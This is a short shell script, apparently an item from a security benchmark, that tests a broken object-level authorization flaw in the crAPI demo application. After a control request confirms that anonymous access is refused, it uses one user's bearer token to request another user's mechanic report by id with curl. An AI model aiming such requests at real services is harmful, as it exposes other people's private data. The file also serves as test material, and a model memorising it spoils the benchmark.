#!/bin/sh
# Ideolect · Securenetes | securenetes-bench | SPDX-License-Identifier: Apache-2.0 | (c) 2026 Mahammadali Palsaniya (Ideolect)
# BOLA: user_b reads a mechanic report for user_a's vehicle by report id.
set -eu
B=${BASE:-http://crapi-web}
CODE=$(curl -sS --max-time 10 -o /dev/null -w '%{http_code}' "$B/workshop/api/mechanic/mechanic_report?report_id=$TARGET_REPORT_ID")
[ "$CODE" = 401 ] || { echo "CONTROL_FAILED anon=$CODE"; exit 2; }
curl -sS --max-time 10 -o /dev/null "$B/identity/api/auth/jwks.json"
echo 'CONTROL_OK'
curl -sS --max-time 10 "$B/workshop/api/mechanic/mechanic_report?report_id=$TARGET_REPORT_ID" -H "Authorization: Bearer $USER_B_TOKEN"; echo